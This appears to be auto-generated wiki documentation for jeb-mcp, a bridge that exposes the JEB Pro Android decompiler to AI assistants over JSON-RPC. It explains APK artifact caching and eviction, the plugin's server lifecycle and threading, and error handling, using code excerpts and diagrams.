| Cache Key | Data Type | Populated By | Purpose |
|-----------|-----------|--------------|---------|
| `"manifest"` | string | `get_manifest()` | Raw manifest XML text |
| `"exported_activities"` | list of strings | `get_all_exported_activities()` | Normalized activity class names |

The cache is cleared whenever a new APK is loaded, as indicated by the comment on line 357: "加载新的apk文件时将被清除" (cleared when loading new APK files).

```mermaid
graph TB
    subgraph "apk_cached_data Dictionary"
        MANIFEST["'manifest' key<br/>→ manifest XML string"]
        ACTIVITIES["'exported_activities' key<br/>→ list of class names"]
    end
    
    subgraph "Cache Lifecycle"
        LOAD["getOrLoadApk() loads<br/>new APK"]
        CLEAR["apk_cached_data.clear()"]
        POPULATE["First call to get_manifest()<br/>or get_all_exported_activities()"]
        REUSE["Subsequent calls return<br/>cached data"]
    end
    
    LOAD --> CLEAR
    CLEAR --> POPULATE
    POPULATE --> MANIFEST
    POPULATE --> ACTIVITIES
    MANIFEST --> REUSE
    ACTIVITIES --> REUSE
```

**Diagram: Per-APK Data Cache Lifecycle**

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:358](), [jeb-mcp/src/jeb_mcp/MCP.py:397](), [jeb-mcp/src/jeb_mcp/MCP.py:422-432](), [jeb-mcp/src/jeb_mcp/MCP.py:465-506]()

---

## Artifact Loading Process

### The getOrLoadApk Function

The `getOrLoadApk(filepath)` function is the central entry point for all artifact access. It implements a load-or-reuse pattern with automatic eviction.

```mermaid
sequenceDiagram
    participant Caller as "@jsonrpc Method"
    participant GetOrLoad as "getOrLoadApk(filepath)"
    participant EngCtx as "engctx (EnginesContext)"
    participant Project as "MCPPluginProject"
    participant Queue as "artifactQueue"
    participant JEB as "JEB Core APIs"
    
    Caller->>GetOrLoad: filepath="/path/to/app.apk"
    GetOrLoad->>EngCtx: loadProject("MCPPluginProject")
    EngCtx-->>GetOrLoad: project
    
    GetOrLoad->>Project: getLiveArtifacts()
    Project-->>GetOrLoad: list of LiveArtifacts
    
    alt Artifact already loaded
        GetOrLoad->>GetOrLoad: Find artifact by filepath match
        GetOrLoad-->>Caller: Return cached IApkUnit
    else Artifact not loaded
        GetOrLoad->>Queue: Check len(artifactQueue)
        
        alt Queue at MAX_OPENED_ARTIFACTS (10)
            Queue->>Queue: getArtifactFromQueue()
            Queue->>JEB: RuntimeProjectUtil.destroyLiveArtifact(oldest)
            JEB-->>Queue: Artifact destroyed
        end
        
        GetOrLoad->>Project: processArtifact(Artifact(filepath, FileInput))
        Project->>JEB: Parse and analyze APK
        JEB-->>Project: LiveArtifact
        Project-->>GetOrLoad: correspondingArtifact
        
        GetOrLoad->>Queue: addArtifactToQueue(correspondingArtifact)
        GetOrLoad->>GetOrLoad: apk_cached_data.clear()
        
        GetOrLoad->>GetOrLoad: correspondingArtifact.getMainUnit()
        GetOrLoad-->>Caller: Return IApkUnit
    end
```

**Diagram: getOrLoadApk Execution Flow**

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

### Step-by-Step Breakdown

#### Step 1: Validate File Existence

```python
if not os.path.exists(filepath):
    raise Exception("File not found: %s" % filepath)
```

The function first validates that the specified file path exists on the filesystem. This prevents attempting to load non-existent files.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:368-369]()

#### Step 2: Load or Access Project

```python
engctx = CTX.getEnginesContext()
project = engctx.loadProject("MCPPluginProject")
```

The function accesses JEB's engines context (stored in the global `CTX` variable) and loads a project named `"MCPPluginProject"`. This project is reused across all artifact loading operations.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:362-371]()

#### Step 3: Check for Existing Artifact

```python
correspondingArtifact = None
for artifact in project.getLiveArtifacts():
    if artifact.getArtifact().getName() == filepath:
        correspondingArtifact = artifact
        break
```

The function iterates through all currently loaded artifacts to check if the requested file is already loaded. The comparison uses the **full filepath** as the artifact name (not just the basename), ensuring that APK files with the same filename but different paths are treated as distinct artifacts.

This design choice is documented in a comment on line 392: "Fix: 直接用filepath而不是basename作为Artifact的名称，否则如果加载了多个同名不同路径的apk，会出现问题" (Use filepath directly instead of basename, otherwise loading multiple APKs with the same name but different paths will cause issues).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:372-377](), [jeb-mcp/src/jeb_mcp/MCP.py:392-395]()

#### Step 4: Eviction if Queue is Full

If the artifact is not already loaded and the queue has reached `MAX_OPENED_ARTIFACTS`, the oldest artifact is evicted:

```python
if len(artifactQueue) >= MAX_OPENED_ARTIFACTS:
    oldestArtifact = getArtifactFromQueue()
    if oldestArtifact:
        oldestArtifactName = oldestArtifact.getArtifact().getName()
        print("Unloading artifact: %s because queue size limit exeeded" % oldestArtifactName)
        RuntimeProjectUtil.destroyLiveArtifact(oldestArtifact)
```

The eviction process:
1. Retrieves the oldest artifact from the front of the queue
2. Extracts its name for logging
3. Calls `RuntimeProjectUtil.destroyLiveArtifact()` to free memory

Note: There is a typo in the log message ("exeeded" instead of "exceeded").

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:380-390]()

#### Step 5: Load New Artifact

If the artifact wasn't in cache, it is loaded using JEB's artifact processing API:

```python
correspondingArtifact = project.processArtifact(
    Artifact(filepath, FileInput(File(filepath)))
)
addArtifactToQueue(correspondingArtifact)
apk_cached_data.clear()
```

The loading process:
1. Creates a new `Artifact` object with the filepath and a `FileInput` wrapper around a Java `File` object
2. Processes the artifact using `project.processArtifact()`, which triggers JEB's full analysis pipeline
3. Adds the newly loaded artifact to the queue
4. Clears the per-APK data cache

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:393-397]()

#### Step 6: Extract and Return Unit

```python
unit = correspondingArtifact.getMainUnit()
if isinstance(unit, IApkUnit):
    return unit
return None
```

The function extracts the main unit from the LiveArtifact. If it's an `IApkUnit` (indicating a valid APK), it's returned. Otherwise, `None` is returned, which can happen when processing JAR files or single DEX files.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:399-403]()

---

## JEB API Integration

### Key JEB Classes Used

The artifact management system relies on several JEB Pro API classes:

```mermaid
classDiagram
    class Artifact {
        +String name
        +IInput input
        +Artifact(name, input)
        +getName() String
    }
    
    class FileInput {
        +File file
        +FileInput(file)
    }
    
    class LiveArtifact {
        +getArtifact() Artifact
        +getMainUnit() IUnit
    }
    
    class IApkUnit {
        <<interface>>
        +getManifest() IManifestUnit
        +getDex() IDexUnit
    }
    
    class RuntimeProjectUtil {
        <<static>>
        +destroyLiveArtifact(LiveArtifact) void
    }
    
    class IEnginesContext {
        +loadProject(name) IRuntimeProject
    }
    
    class IRuntimeProject {
        +getLiveArtifacts() List~LiveArtifact~
        +processArtifact(Artifact) LiveArtifact
    }
    
    FileInput --> Artifact : "wrapped by"
    Artifact --> LiveArtifact : "processed into"
    LiveArtifact --> IApkUnit : "contains"
    RuntimeProjectUtil ..> LiveArtifact : "destroys"
    IEnginesContext --> IRuntimeProject : "loads"
    IRuntimeProject --> LiveArtifact : "manages"
```

**Diagram: JEB API Class Relationships in Artifact Management**

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:8-20]()

### Artifact Lifecycle States

```mermaid
stateDiagram-v2
    [*] --> Unloaded: APK file exists on disk
    
    Unloaded --> Loading: getOrLoadApk() called
    
    Loading --> Queued: processArtifact() completes<br/>addArtifactToQueue()
    
    Queued --> Active: Subsequent API calls reuse artifact
    
    Active --> Active: Cache hit in getLiveArtifacts()
    
    Queued --> Evicting: Queue exceeds MAX_OPENED_ARTIFACTS
    Active --> Evicting: Queue exceeds MAX_OPENED_ARTIFACTS
    
    Evicting --> Destroyed: RuntimeProjectUtil.destroyLiveArtifact()
    
    Destroyed --> [*]
    
    note right of Queued
        Artifact is in artifactQueue
        apk_cached_data may contain
        manifest and activity data
    end note
    
    note right of Evicting
        Oldest artifact in queue
        is removed and destroyed
    end note
```

**Diagram: Artifact Lifecycle States**

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

---

## Usage Patterns in JSON-RPC Methods

All JSON-RPC methods that operate on APK files follow the same pattern: they call `getOrLoadApk(filepath)` to obtain an `IApkUnit` instance, then perform operations on it.

### Example: get_manifest

```python
@jsonrpc
def get_manifest(filepath):
    apk = getOrLoadApk(filepath)
    if apk is None:
        return None
    
    if "manifest" in apk_cached_data:
        return apk_cached_data["manifest"]
    
    man = apk.getManifest()
    doc = man.getFormatter().getPresentation(0).getDocument()
    text = TextDocumentUtil.getText(doc)
    apk_cached_data["manifest"] = text
    return text
```

This method demonstrates:
1. Calling `getOrLoadApk()` to ensure the APK is loaded
2. Checking `apk_cached_data` for a cached result
3. Computing and caching the result if not present

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:406-432]()

### Example: get_class_decompiled_code

```python
@jsonrpc
def get_class_decompiled_code(filepath, class_signature):
    apk = getOrLoadApk(filepath)
    if apk is None:
        return None
    
    codeUnit = apk.getDex()
    clazz = codeUnit.getClass(class_signature)
    # ... decompilation logic
```

Decompilation methods don't use `apk_cached_data` because decompiled code is already cached internally by JEB's `DecompilerHelper`.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:561-594]()

### Complete List of Methods Using getOrLoadApk

All of the following JSON-RPC methods invoke `getOrLoadApk()`:

| Method | Cache Usage | Purpose |
|--------|-------------|---------|
| `get_manifest` | Yes (`"manifest"`) | Retrieve AndroidManifest.xml |
| `get_all_exported_activities` | Yes (`"exported_activities"`) | Parse and normalize exported activities |
| `get_exported_activities_count` | Indirect (via `get_all_exported_activities`) | Count exported activities |
| `get_an_exported_activity_by_index` | Indirect (via `get_all_exported_activities`) | Retrieve specific activity by index |
| `get_method_decompiled_code` | No | Decompile specific method |
| `get_class_decompiled_code` | No | Decompile entire class |
| `get_method_callers` | No | Find cross-references to method |
| `get_method_overrides` | No | Find method overrides |
| `get_superclass` | No | Get superclass signature |
| `get_interfaces` | No | Get implemented interfaces |
| `get_class_methods` | No | List all methods in class |
| `get_class_fields` | No | List all fields in class |
| `rename_class_name` | No | Modify class name |
| `rename_method_name` | No | Modify method name |
| `rename_class_field` | No | Modify field name |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:406-811]()

---

## Memory Management Considerations

### Why 10 Artifacts?

The `MAX_OPENED_ARTIFACTS = 10` limit represents a trade-off:

**Benefits of a larger cache:**
- Faster access to recently analyzed APKs
- Reduced reprocessing overhead
- Better support for comparative analysis across multiple APKs

**Costs of a larger cache:**
- Each APK can consume 100s of MB to several GB of memory when fully decompiled
- JEB Pro runs in a JVM with finite heap space
- Long-running analysis sessions could exhaust memory

The value of 10 was likely chosen empirically based on typical APK sizes and available memory on development machines.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:355]()

### Cache Invalidation

The `apk_cached_data` dictionary is cleared on every call to `getOrLoadApk()` when a new artifact is actually loaded (not when returning a cached artifact). This approach has implications:

**Correct behavior:**
- When switching to a different APK, cached data from the previous APK is discarded
- When repeatedly accessing the same APK, cached data persists

**Potential issue:**
- If multiple APKs are loaded in an interleaved pattern, cached data may be cleared unnecessarily
- Example: Loading APK A, then APK B, then querying APK A again will have cleared A's cached data

This design assumes that most analysis workflows focus on one APK at a time, with occasional switches to different APKs.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:397]()

### Eviction Strategy: FIFO vs LRU

The current implementation uses a **FIFO (First-In-First-Out)** eviction strategy: the oldest loaded artifact is always evicted first, regardless of recent access patterns.

An **LRU (Least Recently Used)** strategy would better match typical usage patterns, where frequently accessed APKs should remain in cache longer. However, implementing LRU would require:
- Tracking last access time for each artifact
- Updating access time on every cache hit
- Searching the queue to find the least recently used artifact

The FIFO approach was likely chosen for simplicity, given that:
- Most analysis sessions focus on a single APK
- The implementation is straightforward and has no performance overhead
- The cache size (10) is large enough for typical workflows

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:380-390]()

---

## Thread Safety

The artifact management system is **not thread-safe**. This is acceptable because:

1. The JSON-RPC server uses a single-threaded HTTP server (`BaseHTTPServer.HTTPServer`)
2. Requests are processed sequentially, one at a time
3. The global `artifactQueue` and `apk_cached_data` are only accessed from the request handler thread

If the system were extended to support concurrent requests, the following would need thread synchronization:
- `artifactQueue` list operations
- `apk_cached_data` dictionary operations  
- JEB API calls (if JEB's API is not thread-safe)

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:259-261](), [jeb-mcp/src/jeb_mcp/MCP.py:296-307]()

---

## Error Handling

### File Not Found

If the specified filepath doesn't exist, `getOrLoadApk()` raises an exception:

```python
if not os.path.exists(filepath):
    raise Exception("File not found: %s" % filepath)
```

This exception propagates up to the JSON-RPC handler, which converts it to a JSON-RPC error response with code `-32603` (Internal error).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:368-369]()

### Non-APK Files

If the file is a JAR or single DEX file (not an APK), `getOrLoadApk()` returns `None`:

```python
unit = correspondingArtifact.getMainUnit()
if isinstance(unit, IApkUnit):
    return unit
return None
```

Calling methods handle this gracefully by checking for `None` and returning early:

```python
apk = getOrLoadApk(filepath)
if apk is None:
    return None
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:399-403]()

### Artifact Processing Failures

If `project.processArtifact()` fails (e.g., corrupted APK, unsupported format), the exception propagates to the JSON-RPC handler. JEB may also print error messages to stdout/stderr, which are visible in the JEB Pro console.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:393-395]()

---

# Page: Plugin Lifecycle

# Plugin Lifecycle

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)

</details>



This document describes the lifecycle management of the MCP.py plugin within JEB Pro, including initialization, thread management, and graceful shutdown. It covers the implementation of the `IScript` interface, the `Server` class lifecycle, and daemon thread architecture.

For information about the JSON-RPC server protocol and request handling, see [JSON-RPC Server](#2.2). For details about APK artifact loading and the 10-artifact cache, see [APK Artifact Management](#2.3).

---

## IScript Interface Implementation

The MCP.py plugin implements JEB Pro's `IScript` interface, which defines the contract for executable scripts within the JEB environment. The interface requires two primary methods: `run()` for initialization and `term()` for cleanup.

### MCP Class Structure

```mermaid
classDiagram
    class IScript {
        <<interface>>
        +run(ctx)
        +term()
    }
    
    class MCP {
        -Server server
        +__init__()
        +run(ctx)
        +term()
    }
    
    class Server {
        -HTTPServer server
        -Thread server_thread
        -bool running
        +start()
        +stop()
        +_run_server()
    }
    
    IScript <|-- MCP : implements
    MCP --> Server : owns
```

**MCP Class Implementation**

The `MCP` class at [jeb-mcp/src/jeb_mcp/MCP.py:817-830]() serves as the entry point for the plugin. It maintains a single `Server` instance and delegates lifecycle operations to it.

| Method | Purpose | Lifecycle Stage |
|--------|---------|-----------------|
| `__init__()` | Creates `Server` instance | Plugin Loading |
| `run(ctx)` | Starts HTTP server, stores context | Plugin Activation |
| `term()` | Stops HTTP server, cleanup | Plugin Termination |

**Global Context Variable**

The `CTX` global variable at [jeb-mcp/src/jeb_mcp/MCP.py:814]() stores the JEB engines context passed to `run()`. This context provides access to JEB's backend engines and is used throughout the plugin for APK operations via `CTX.getEnginesContext()` at [jeb-mcp/src/jeb_mcp/MCP.py:362]().

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:8](), [jeb-mcp/src/jeb_mcp/MCP.py:814-830]()

---

## Server Lifecycle Management

The `Server` class at [jeb-mcp/src/jeb_mcp/MCP.py:263-320]() manages the HTTP server that handles JSON-RPC requests. It encapsulates all threading logic and server state management.

### Server Class Architecture

```mermaid
stateDiagram-v2
    [*] --> Initialized: MCP.__init__()
    
    Initialized --> Starting: server.start() called
    
    state Starting {
        [*] --> CreatingThread: Create daemon Thread
        CreatingThread --> BindingPort: Thread starts _run_server()
        BindingPort --> ServerLoop: MCPHTTPServer created
        
        BindingPort --> PortError: OSError (port in use)
        PortError --> [*]
    }
    
    Starting --> Running: serve_forever() started
    
    state Running {
        [*] --> Listening
        Listening --> ProcessingRequest: JSON-RPC request
        ProcessingRequest --> Listening: Response sent
    }
    
    Running --> Stopping: server.stop() called
    
    state Stopping {
        [*] --> ShuttingDown: server.shutdown()
        ShuttingDown --> Closing: server.server_close()
        Closing --> JoiningThread: thread.join()
        JoiningThread --> [*]
    }
    
    Stopping --> [*]
```

### Server State Variables

The `Server` class maintains three key state variables at [jeb-mcp/src/jeb_mcp/MCP.py:267-270]():

| Variable | Type | Purpose |
|----------|------|---------|
| `server` | `MCPHTTPServer` or `None` | The HTTP server instance |
| `server_thread` | `Thread` or `None` | The daemon thread running the server |
| `running` | `bool` | Flag indicating server operational state |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:263-320]()

---

## Thread Architecture

The plugin uses a daemon thread to run the HTTP server independently of JEB Pro's main thread. This design ensures that the server does not block the JEB UI and can be cleanly terminated when JEB shuts down.

### Thread Model

```mermaid
graph TB
    subgraph "JEB Pro Main Thread"
        JEBUI["JEB UI"]
        SCRIPT_EXEC["Script Execution<br/>(File→Scripts→MCP)"]
        MCP_RUN["MCP.run(ctx)"]
        MCP_TERM["MCP.term()"]
    end
    
    subgraph "Daemon Server Thread"
        THREAD_START["Thread.start()"]
        RUN_SERVER["Server._run_server()"]
        HTTP_CREATE["MCPHTTPServer()"]
        SERVE_FOREVER["serve_forever()"]
        REQUEST_LOOP["Handle JSON-RPC Requests"]
    end
    
    JEBUI --> SCRIPT_EXEC
    SCRIPT_EXEC --> MCP_RUN
    MCP_RUN -->|"server.start()"| THREAD_START
    THREAD_START -->|"daemon=True"| RUN_SERVER
    RUN_SERVER --> HTTP_CREATE
    HTTP_CREATE --> SERVE_FOREVER
    SERVE_FOREVER --> REQUEST_LOOP
    REQUEST_LOOP -->|"loop"| REQUEST_LOOP
    
    JEBUI -->|"on shutdown"| MCP_TERM
    MCP_TERM -->|"server.stop()"| SERVE_FOREVER
    SERVE_FOREVER -->|"shutdown()"| THREAD_START
```

### Daemon Thread Configuration

The server thread is configured as a daemon thread at [jeb-mcp/src/jeb_mcp/MCP.py:278-279]():

```python
self.server_thread = threading.Thread(target=self._run_server)
self.server_thread.daemon = True
```

**Python 2.7 Compatibility Note:** The `daemon` attribute must be set after thread creation rather than passed to the constructor, as Python 2.7 (Jython) does not support the `daemon` parameter in `threading.Thread()`.

**Why Daemon Threads:**
- Daemon threads do not prevent JEB Pro from exiting
- JEB can shut down cleanly without waiting for server thread completion
- Appropriate for background server processes that should not outlive the parent application

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:272-281]()

---

## Startup Process

The plugin startup follows a specific sequence from user activation to server readiness.

### Startup Sequence

```mermaid
sequenceDiagram
    participant User
    participant JEB_UI as "JEB Pro UI"
    participant MCP as "MCP Instance"
    participant Server as "Server Instance"
    participant Thread as "Daemon Thread"
    participant HTTPServer as "MCPHTTPServer"
    
    User->>JEB_UI: Execute MCP.py<br/>(File→Scripts→MCP)
    activate JEB_UI
    
    JEB_UI->>MCP: __init__()
    activate MCP
    MCP->>Server: Server()
    activate Server
    Server-->>MCP: server instance
    deactivate Server
    MCP-->>JEB_UI: MCP instance
    
    JEB_UI->>MCP: run(ctx)
    MCP->>MCP: Set global CTX = ctx
    MCP->>Server: start()
    activate Server
    
    Server->>Server: Check if running
    
    Server->>Thread: Create Thread(target=_run_server)
    activate Thread
    Server->>Thread: Set daemon = True
    Server->>Thread: start()
    Server-->>MCP: Returns immediately
    deactivate Server
    
    Thread->>Server: _run_server()
    activate Server
    Server->>HTTPServer: MCPHTTPServer(127.0.0.1:16161)
    activate HTTPServer
    
    alt Port Binding Success
        HTTPServer-->>Server: Server created
        Server->>Server: Print "[MCP] Server started"
        Server->>HTTPServer: serve_forever()
        HTTPServer->>HTTPServer: Listen for requests
        Note over HTTPServer: Server ready for<br/>JSON-RPC calls
    else Port Already In Use
        HTTPServer-->>Server: OSError (errno 98/10048)
        Server->>Server: Print error message
        Server->>Server: Set running = False
        deactivate HTTPServer
    end
    
    deactivate Server
    deactivate Thread
    
    MCP-->>JEB_UI: Returns
    deactivate MCP
    deactivate JEB_UI
```

### Manual Activation Requirement

Unlike some plugin systems, MCP.py requires **manual activation** by the user. The plugin is not automatically loaded when JEB Pro starts. Users must explicitly run the script via the JEB UI menu: **File → Scripts → MCP**.

### Port Binding and Error Handling

The server attempts to bind to `127.0.0.1:16161` at [jeb-mcp/src/jeb_mcp/MCP.py:264-265](). If the port is already in use, the startup fails with an error message at [jeb-mcp/src/jeb_mcp/MCP.py:309-312]():

| Error Code | OS | Meaning |
|------------|-----|---------|
| `errno 98` | Linux | `EADDRINUSE` - Address already in use |
| `errno 10048` | Windows | `WSAEADDRINUSE` - Address already in use |

**Note:** The error message incorrectly references "Port 13337" at [jeb-mcp/src/jeb_mcp/MCP.py:312](), but the actual port is 16161.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:272-320](), [jeb-mcp/src/jeb_mcp/MCP.py:822-826]()

---

## Shutdown Process

The plugin shutdown is triggered when JEB Pro exits or when the user manually stops the plugin. The `term()` method ensures graceful cleanup of server resources.

### Shutdown Sequence

```mermaid
sequenceDiagram
    participant JEB_UI as "JEB Pro UI"
    participant MCP as "MCP Instance"
    participant Server as "Server Instance"
    participant HTTPServer as "MCPHTTPServer"
    participant Thread as "Daemon Thread"
    
    JEB_UI->>MCP: term()
    activate MCP
    
    MCP->>Server: stop()
    activate Server
    
    Server->>Server: Check if running
    alt Server is Running
        Server->>Server: Set running = False
        
        Server->>HTTPServer: shutdown()
        activate HTTPServer
        Note over HTTPServer: Stops serve_forever() loop
        HTTPServer-->>Server: Returns
        deactivate HTTPServer
        
        Server->>HTTPServer: server_close()
        activate HTTPServer
        Note over HTTPServer: Closes socket
        HTTPServer-->>Server: Returns
        deactivate HTTPServer
        
        Server->>Thread: join()
        activate Thread
        Note over Thread: Wait for thread to finish
        Thread-->>Server: Thread terminated
        deactivate Thread
        
        Server->>Server: Set server = None
        Server->>Server: Print "[MCP] Server stopped"
    else Server Not Running
        Server->>Server: Do nothing
    end
    
    Server-->>MCP: Returns
    deactivate Server
    
    MCP-->>JEB_UI: Returns
    deactivate MCP
```

### Cleanup Operations

The `stop()` method at [jeb-mcp/src/jeb_mcp/MCP.py:283-294]() performs three critical cleanup operations in order:

1. **shutdown()**: Stops the `serve_forever()` loop in the server thread
2. **server_close()**: Closes the underlying socket and releases the port
3. **join()**: Waits for the server thread to complete execution

This sequence ensures:
- No new requests are accepted after shutdown begins
- The port 16161 is released for future use
- The thread terminates cleanly without resource leaks

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:283-294](), [jeb-mcp/src/jeb_mcp/MCP.py:828-829]()

---

## Connection Management

The `MCPHTTPServer` class at [jeb-mcp/src/jeb_mcp/MCP.py:259-260]() configures the HTTP server with `allow_reuse_address = False`. This prevents immediate reuse of the port after shutdown, which can help avoid race conditions when restarting the plugin.

### Server Configuration

```mermaid
graph LR
    subgraph "MCPHTTPServer Configuration"
        CLASS["MCPHTTPServer"]
        PARENT["BaseHTTPServer.HTTPServer"]
        REUSE["allow_reuse_address = False"]
    end
    
    subgraph "Request Handling"
        HANDLER["JSONRPCRequestHandler"]
        POST["do_POST()"]
        DISPATCH["RPCRegistry.dispatch()"]
    end
    
    CLASS -->|"inherits from"| PARENT
    CLASS -.->|"configured with"| REUSE
    CLASS -->|"uses"| HANDLER
    HANDLER --> POST
    POST --> DISPATCH
```

**Port Reuse Behavior:**
- `allow_reuse_address = False` means the port cannot be reused immediately after `server_close()`
- This prevents "port already in use" errors if the plugin is stopped and restarted quickly
- The OS enforces a TIME_WAIT period before the port becomes available again

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:259-260](), [jeb-mcp/src/jeb_mcp/MCP.py:299-301]()

---

## Error Handling

The plugin implements error handling for common failure scenarios during initialization and operation.

### Initialization Errors

| Error Condition | Detection Point | Handling |
|----------------|-----------------|----------|
| Port already in use | [jeb-mcp/src/jeb_mcp/MCP.py:308-312]() | Print error, set `running = False`, exit thread |
| Generic server error | [jeb-mcp/src/jeb_mcp/MCP.py:316-317]() | Print error message, set `running = False` |
| Server already running | [jeb-mcp/src/jeb_mcp/MCP.py:273-275]() | Print message, return early |

### Exception Handling in Server Thread

The `_run_server()` method at [jeb-mcp/src/jeb_mcp/MCP.py:296-320]() wraps the entire server initialization in a try-except-finally block:

```python
try:
    # Create and start server
except OSError as e:
    # Handle port binding errors
except Exception as e:
    # Handle other errors
finally:
    self.running = False
```

The `finally` clause ensures that `running` is always set to `False` when the thread exits, preventing inconsistent state.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:296-320]()

---

## Lifecycle State Transitions

The complete lifecycle of the plugin from JEB startup to shutdown can be visualized as a state machine.

### Complete Lifecycle State Machine

```mermaid
stateDiagram-v2
    [*] --> PluginAvailable: JEB Pro Starts
    
    PluginAvailable --> PluginLoading: User executes MCP.py
    
    state PluginLoading {
        [*] --> CreatingMCP: MCP.__init__()
        CreatingMCP --> CreatingServer: Server.__init__()
        CreatingServer --> Ready: Instances created
        Ready --> [*]
    }
    
    PluginLoading --> PluginInitialized
    
    PluginInitialized --> ServerStarting: MCP.run(ctx) called
    
    state ServerStarting {
        [*] --> SettingContext: CTX = ctx
        SettingContext --> StartingThread: server.start()
        StartingThread --> ThreadRunning: daemon thread created
        ThreadRunning --> [*]
    }
    
    ServerStarting --> ServerOperational
    
    state ServerOperational {
        [*] --> Binding: Bind 127.0.0.1:16161
        Binding --> Listening: serve_forever()
        
        state Listening {
            [*] --> Idle
            Idle --> Processing: JSON-RPC request
            Processing --> Executing: RPCRegistry.dispatch()
            Executing --> Responding: Return result
            Responding --> Idle
        }
        
        Binding --> BindError: Port in use
        BindError --> [*]
    }
    
    ServerOperational --> ServerStopping: MCP.term() or JEB exit
    
    state ServerStopping {
        [*] --> ShuttingDown: server.shutdown()
        ShuttingDown --> ClosingSocket: server.server_close()
        ClosingSocket --> WaitingThread: thread.join()
        WaitingThread --> CleanedUp: server = None
        CleanedUp --> [*]
    }
    
    ServerStopping --> PluginTerminated
    
    PluginTerminated --> [*]
```

### State Persistence

The plugin maintains minimal state across its lifecycle:

- **Artifact Cache**: The 10-artifact queue at [jeb-mcp/src/jeb_mcp/MCP.py:334]() persists across requests but is cleared when new APKs are loaded
- **Cached Data**: The `apk_cached_data` dict at [jeb-mcp/src/jeb_mcp/MCP.py:358]() persists per-APK data but is cleared on new APK loads
- **Global Context**: The `CTX` variable at [jeb-mcp/src/jeb_mcp/MCP.py:814]() persists for the plugin's lifetime
- **RPC Registry**: The `rpc_registry` at [jeb-mcp/src/jeb_mcp/MCP.py:154]() is populated at module load time and persists

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:154](), [jeb-mcp/src/jeb_mcp/MCP.py:334](), [jeb-mcp/src/jeb_mcp/MCP.py:358](), [jeb-mcp/src/jeb_mcp/MCP.py:814]()

---

## Integration with JEB Pro

The plugin integrates with JEB Pro's script execution environment through the `IScript` interface and the engines context.

### JEB Context Usage

```mermaid
graph TB
    subgraph "JEB Pro Environment"
        JEB_APP["JEB Application"]
        ENGINES["Engines Context"]
        PROJECT["Projects"]
        ARTIFACTS["Live Artifacts"]
    end
    
    subgraph "MCP Plugin"
        RUN["MCP.run(ctx)"]
        CTX_VAR["Global CTX Variable"]
        GET_ENGINE["CTX.getEnginesContext()"]
        LOAD_PROJECT["engctx.loadProject()"]
    end
    
    subgraph "API Methods"
        GET_APK["getOrLoadApk()"]
        GET_MANIFEST["get_manifest()"]
        GET_METHOD["get_method_decompiled_code()"]
    end
    
    JEB_APP --> RUN
    RUN -->|"stores ctx"| CTX_VAR
    
    CTX_VAR --> GET_ENGINE
    GET_ENGINE --> ENGINES
    
    ENGINES --> LOAD_PROJECT
    LOAD_PROJECT --> PROJECT
    PROJECT --> ARTIFACTS
    
    GET_APK --> GET_ENGINE
    GET_MANIFEST --> GET_APK
    GET_METHOD --> GET_APK
```

The engines context obtained via `CTX.getEnginesContext()` at [jeb-mcp/src/jeb_mcp/MCP.py:362]() provides access to:

- **Project Management**: Loading and unloading projects via `loadProject()`
- **Artifact Processing**: Loading APK files and managing live artifacts
- **Analysis Engines**: Decompilers, disassemblers, and other analysis components

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:361-403](), [jeb-mcp/src/jeb_mcp/MCP.py:814-826]()

---

## Summary

The MCP.py plugin lifecycle is characterized by:

1. **Manual Activation**: Users must explicitly run the script in JEB Pro
2. **Daemon Threading**: The HTTP server runs on a non-blocking daemon thread
3. **Stateful Context**: The JEB engines context is stored globally and persists throughout the plugin's lifetime
4. **Graceful Shutdown**: The `term()` method ensures proper cleanup with ordered shutdown, socket closure, and thread joining
5. **Error Resilience**: Port conflicts and server errors are caught and logged without crashing JEB Pro

This design allows the plugin to provide a persistent JSON-RPC server endpoint while remaining compatible with JEB Pro's Python 2.7/Jython environment and not interfering with the main application's operation.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:1-830]()

---

# Page: FastMCP Server

# FastMCP Server

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



The FastMCP Server is the client-facing component of jebmcp that translates the MCP (Model Context Protocol) stdio-based protocol into HTTP-based JSON-RPC requests to the JEB Pro plugin. It enables AI-powered tools like RooCode, Cline, and Cursor to interact with JEB Pro's decompilation and analysis capabilities through a standardized interface.

This page covers the FastMCP server's architecture, protocol translation mechanism, and execution model. For information about the JEB plugin that receives these requests, see [JEB Pro Plugin (MCP.py)](#2). For detailed instructions on running the server, see [Running the Server](#3.3). For API method documentation, see [API Reference](#4).

---

## Purpose and Role

The FastMCP server serves as a **protocol bridge** between two incompatible communication models:

